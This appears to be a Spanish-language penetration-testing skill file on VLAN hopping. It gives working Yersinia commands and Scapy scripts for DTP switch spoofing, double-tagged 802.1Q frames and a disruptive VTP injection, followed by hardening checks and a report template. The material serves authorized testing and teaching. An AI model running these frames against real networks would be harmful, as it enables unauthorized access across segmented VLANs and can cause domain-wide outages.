---
name: realizacion-de-ataque-de-salto-de-vlan
description: >-
  Simula ataques de salto de VLAN (VLAN hopping) utilizando técnicas de suplantación de switch
  (switch spoofing) y doble etiquetado 802.1Q en entornos de laboratorio autorizados para probar
  la efectividad de la segmentación por VLAN y la seguridad de los puertos de switch. Úsese durante
  una prueba de penetración autorizada para validar el endurecimiento de puertos troncales, confirmar
  que DTP esté deshabilitado en puertos de acceso y demostrar el riesgo de evasión de segmentación
  de Capa 2 a los equipos de red.
domain: cybersecurity
subdomain: network-security
tags:
- seguridad-red
- salto-vlan
- ataque-capa2
- seguridad-switch
- 802.1q
nist_csf:
- PR.IR-01
- DE.CM-01
- ID.AM-03
- PR.DS-02
mitre_attack:
- T1046
- T1040
- T1557
- T1071
- T1027
---
# Realización de ataque de salto de VLAN (VLAN Hopping)

## Cuándo usar

- Al probar la efectividad de la segmentación de red basada en VLAN durante pruebas de penetración autorizadas
- Al validar que las configuraciones de puertos troncales de switch impidan el acceso no autorizado a otras VLANs
- Al evaluar si el etiquetado 802.1Q y las configuraciones de VLAN nativa resisten ataques de doble etiquetado
- Al demostrar a los equipos de red por qué el endurecimiento adecuado de switches es crítico para el aislamiento entre zonas
- Al verificar que DTP (Dynamic Trunking Protocol) esté deshabilitado en todos los puertos de acceso

**No usar** en switches de producción sin autorización explícita y aprobación de gestión de cambios, contra VLANs de infraestructura crítica (SCADA, dispositivos médicos) sin controles de seguridad, ni como vector de denegación de servicio.

## Requisitos previos

- Autorización por escrito que especifique las VLANs y switches dentro del alcance de las pruebas
- Acceso físico o virtual a un puerto de acceso de switch en la red objetivo
- Herramientas de salto de VLAN Yersinia, Scapy y frogger instaladas en Kali Linux
- Comprensión del trunking 802.1Q, DTP y etiquetado VLAN a nivel de trama
- Acceso a la CLI del switch para verificar configuraciones (solo lectura es suficiente)
- Wireshark para capturar y verificar tramas etiquetadas


> **Aviso legal:** Esta habilidad es únicamente para pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de su propiedad o para los cuales no tenga permiso por escrito es ilegal y puede violar las leyes de fraude informático.

## Flujo de trabajo

### Paso 1: Enumerar la configuración de VLAN

```bash
# Identify the current VLAN assignment of the attacker port
ip link show eth0
cat /proc/net/vlan/config 2>/dev/null

# Use CDP/LLDP to discover switch information
sudo tcpdump -nn -v -i eth0 -s 1500 -c 1 'ether proto 0x88cc' 2>/dev/null
# Or use lldpd
lldpcli show neighbors

# If CDP is enabled, capture CDP frames
sudo tcpdump -nn -v -i eth0 -s 1500 -c 1 'ether[20:2] == 0x2000'

# Use Yersinia to discover DTP and VTP information
sudo yersinia -G &
# Or command line:
sudo yersinia dtp -attack 0 -interface eth0
# This listens for DTP frames to learn trunk negotiation status

# Nmap to identify hosts on other VLANs (if routing exists)
nmap -sn 10.10.10.0/24 10.10.20.0/24 10.10.30.0/24
```

### Paso 2: Intentar suplantación de switch (ataque DTP)

```bash
# Use Yersinia to send DTP frames and negotiate a trunk
sudo yersinia dtp -attack 1 -interface eth0

# This sends DTP desirable frames to convert the access port to a trunk
# If successful, the port becomes a trunk carrying all VLANs

# Alternatively, use Scapy to craft DTP frames
python3 << 'PYEOF'
from scapy.all import *
from scapy.contrib.dtp import *

# Send DTP desirable frame to negotiate trunk
dtp_frame = (
    Ether(dst="01:00:0c:cc:cc:cc", src=get_if_hwaddr("eth0")) /
    LLC(dsap=0xaa, ssap=0xaa, ctrl=3) /
    SNAP(OUI=0x00000c, code=0x2004) /
    DTP(tlvlist=[
        DTPDomain(type=0x0001, domain=""),
        DTPStatus(type=0x0002, status=b"\x03"),  # Desirable
        DTPType(type=0x0003, dtptype=b"\xa5"),    # 802.1Q trunk
        DTPNeighbor(type=0x0004, neighbor=get_if_hwaddr("eth0"))
    ])
)

sendp(dtp_frame, iface="eth0", count=10, inter=1)
print("[*] DTP desirable frames sent. Check if trunk is negotiated.")
PYEOF

# If trunk negotiation succeeds, verify by capturing tagged frames
sudo tcpdump -en -i eth0 'vlan' -c 10

# Create VLAN subinterfaces to access other VLANs
sudo modprobe 8021q
sudo ip link add link eth0 name eth0.10 type vlan id 10
sudo ip addr add 10.10.10.99/24 dev eth0.10
sudo ip link set eth0.10 up

sudo ip link add link eth0 name eth0.20 type vlan id 20
sudo ip addr add 10.10.20.99/24 dev eth0.20
sudo ip link set eth0.20 up

# Verify access to other VLANs
ping -c 3 10.10.10.1
ping -c 3 10.10.20.1
```

### Paso 3: Intentar ataque de doble etiquetado

```bash
# Double tagging works when:
# 1. Attacker is on the native VLAN of the trunk
# 2. Target VLAN is different from the native VLAN
# 3. The switch strips the outer tag and forwards the inner tag

python3 << 'PYEOF'
from scapy.all import *

# Craft double-tagged frame
# Outer tag: Native VLAN (e.g., VLAN 1)
# Inner tag: Target VLAN (e.g., VLAN 20 - server VLAN)
target_ip = "10.10.20.10"
target_mac = "ff:ff:ff:ff:ff:ff"

double_tagged = (
    Ether(dst=target_mac, src=get_if_hwaddr("eth0")) /
    Dot1Q(vlan=1) /       # Outer tag: native VLAN (will be stripped)
    Dot1Q(vlan=20) /      # Inner tag: target VLAN (will be forwarded)
    IP(dst=target_ip, src="10.10.20.99") /
    ICMP(type=8)           # Echo request
)

# Send the double-tagged frame
sendp(double_tagged, iface="eth0", count=5, inter=1)
print("[*] Double-tagged frames sent targeting VLAN 20")
print("[!] Note: Double tagging is unidirectional - no responses expected")
PYEOF

# Use frogger for automated VLAN hopping
# frogger identifies native VLAN and attempts double tagging
sudo frogger

# Verify with Wireshark capture on the target VLAN (if possible)
# On a monitoring port in VLAN 20:
tshark -i eth1 -Y "vlan.id == 20 and icmp" -c 10
```

### Paso 4: Probar ataques VTP (VLAN Trunking Protocol)

```bash
# If VTP is in use, attempt to inject a VTP message with higher revision number
# This can overwrite VLAN database across all switches in the domain

python3 << 'PYEOF'
from scapy.all import *

# Craft VTP summary advertisement with high revision number
# WARNING: This can disrupt the entire VLAN domain if successful
vtp_frame = (
    Ether(dst="01:00:0c:cc:cc:cc", src=get_if_hwaddr("eth0")) /
    LLC(dsap=0xaa, ssap=0xaa, ctrl=3) /
    SNAP(OUI=0x00000c, code=0x2003) /
    Raw(load=bytes([
        0x02,                    # Version 2
        0x01,                    # Summary advertisement
        0x00,                    # Followers
        0x06,                    # Domain name length
        0x54, 0x45, 0x53, 0x54, # Domain: "TEST"
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0xFF, 0xFF, # High revision number
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, # MD5 digest (zeros for lab)
    ]))
)

# Only send in authorized lab environments
sendp(vtp_frame, iface="eth0", count=1)
print("[*] VTP summary advertisement sent")
PYEOF
```

### Paso 5: Verificar debilidades de configuración del switch

```bash
# On the switch (with read access), check for misconfigurations:

# Check DTP status on access ports (should be nonegotiate)
# show interfaces <interface> switchport
# Expected: Administrative Mode: static access
#           Negotiation of Trunking: Off

# Check native VLAN configuration (should not be VLAN 1)
# show interfaces trunk
# Expected: Native VLAN not matching any user VLAN

# Check VTP mode (should be transparent or off)
# show vtp status
# Expected: VTP Mode: Transparent

# Check unused ports are disabled
# show interfaces status | include disabled

# Verify port security is enabled
# show port-security
```

### Paso 6: Documentar hallazgos y remediación

```bash
# Clean up VLAN subinterfaces
sudo ip link del eth0.10 2>/dev/null
sudo ip link del eth0.20 2>/dev/null

# Stop any running attack tools
sudo killall yersinia 2>/dev/null

# Document all test results with timestamps
cat > vlan_hopping_report.txt << 'EOF'
VLAN Hopping Test Results
=========================
Test Date: $(date)
Tester: Security Assessment Team
Authorization: PENTEST-2024-0847

Test 1: DTP Switch Spoofing
  Result: VULNERABLE - Port negotiated trunk in 3 seconds
  Access gained to: VLANs 1, 10, 20, 30, 40

Test 2: Double Tagging
  Result: VULNERABLE - Frames reached VLAN 20 from VLAN 1
  Note: Unidirectional only (no return traffic)

Test 3: VTP Attack
  Result: NOT TESTED - VTP in transparent mode
EOF
```

## Conceptos clave

| Término | Definición |
|---------|------------|
| **Salto de VLAN (VLAN Hopping)** | Técnica de ataque de Capa 2 que permite a un atacante acceder al tráfico de VLANs a las que no está autorizado, evadiendo la segmentación de red |
| **DTP (Dynamic Trunking Protocol)** | Protocolo propietario de Cisco que negocia automáticamente enlaces troncales entre switches; vulnerable a suplantación cuando no se deshabilita en puertos de acceso |
| **Doble etiquetado (Double Tagging)** | Ataque que encapsula una trama con dos etiquetas 802.1Q, explotando el procesamiento de VLAN nativa del switch para reenviar la trama interna a otra VLAN |
| **VLAN nativa** | VLAN asignada a tramas sin etiquetar en un puerto troncal; malas configuraciones donde coincide con una VLAN de usuario habilitan ataques de doble etiquetado |
| **VTP (VLAN Trunking Protocol)** | Protocolo de Cisco para propagar cambios de la base de datos de VLAN entre switches; en modo servidor, un mensaje VTP malicioso con mayor número de revisión puede sobrescribirla |
| **802.1Q** | Estándar IEEE para etiquetado de VLAN que inserta una etiqueta de 4 bytes en tramas Ethernet para identificar la pertenencia a una VLAN en enlaces troncales |

## Herramientas y sistemas

- **Yersinia**: Framework de ataques de Capa 2 compatible con DTP, VTP, STP, CDP, DHCP y 802.1Q con modos GUI y CLI
- **Scapy**: Biblioteca de Python para manipulación de paquetes que permite crear tramas 802.1Q de doble etiquetado y paquetes de negociación DTP personalizados
- **frogger**: Herramienta de salto de VLAN que automatiza el descubrimiento de VLAN nativa y ataques de doble etiquetado
- **Wireshark**: Analizador de paquetes para verificar el contenido de las etiquetas VLAN y confirmar la entrega de tramas a la VLAN objetivo
- **tcpdump**: Herramienta de captura por línea de comandos para monitorear tramas etiquetadas 802.1Q y tráfico de protocolos DTP/VTP

## Escenarios comunes

### Escenario: Prueba de segmentación VLAN en un entorno de datos de titulares de tarjetas PCI-DSS

**Contexto**: Un minorista necesita verificar que su entorno de datos de titulares de tarjetas (CDE) en la VLAN 50 esté debidamente aislado de la red corporativa (VLAN 10) y del WiFi de invitados (VLAN 30). La red usa switches Cisco Catalyst con trunking 802.1Q. La evaluación está autorizada para probar desde un puerto en la VLAN 10.

**Enfoque**:
1. Conectarse a un puerto de acceso en la VLAN 10 y escuchar tramas DTP para determinar el estado de negociación troncal
2. Enviar tramas DTP desirable con Yersinia — el puerto negocia con éxito un enlace troncal porque DTP no estaba deshabilitado
3. Crear una subinterfaz VLAN 50 e intentar alcanzar sistemas del CDE (10.10.50.0/24) — exitoso, demostrando evasión de la segmentación
4. Intentar doble etiquetado desde la VLAN 1 (VLAN nativa) hacia la VLAN 50 — también exitoso porque la VLAN nativa es la VLAN 1
5. Documentar que la segmentación VLAN falla como control PCI-DSS debido a mala configuración de DTP
6. Recomendar deshabilitar DTP en todos los puertos de acceso, cambiar la VLAN nativa a una VLAN sin uso y habilitar seguridad de puertos

**Errores comunes**:
- La suplantación DTP puede provocar cambios en la topología spanning-tree que interrumpan la conectividad de red
- El doble etiquetado puede no funcionar si la VLAN nativa no es la VLAN 1 o si el switch está configurado correctamente
- Los ataques VTP en un entorno de producción pueden eliminar VLANs en todo el dominio de conmutación, provocando interrupciones generalizadas
- Olvidar eliminar las subinterfaces VLAN tras finalizar la prueba, dejando habilitado el acceso no autorizado

## Formato de salida

```
## VLAN Hopping Assessment Report

**Test ID**: VLAN-HOP-2024-001
**Switch Under Test**: Core-SW1 (Cisco Catalyst 9300)
**Attacker Port**: Gi1/0/24 (VLAN 10)
**Target VLANs**: VLAN 20 (Servers), VLAN 50 (CDE)

### Test Results

| Attack | Target VLAN | Result | Impact |
|--------|-------------|--------|--------|
| DTP Switch Spoofing | All VLANs | VULNERABLE | Full trunk access gained |
| Double Tagging | VLAN 50 | VULNERABLE | Unidirectional access to CDE |
| VTP Injection | N/A | NOT VULNERABLE | VTP transparent mode |

### Root Causes
1. DTP not disabled on access port Gi1/0/24 (Administrative mode: dynamic auto)
2. Native VLAN is VLAN 1 (default) on all trunk links
3. Unused ports not shutdown on the switch

### Remediation
1. Disable DTP on all access ports: `switchport nonegotiate`
2. Set all access ports to static mode: `switchport mode access`
3. Change native VLAN to unused VLAN: `switchport trunk native vlan 999`
4. Shutdown all unused ports: `shutdown`
5. Enable port security on access ports
6. Set VTP to transparent mode on all switches
```
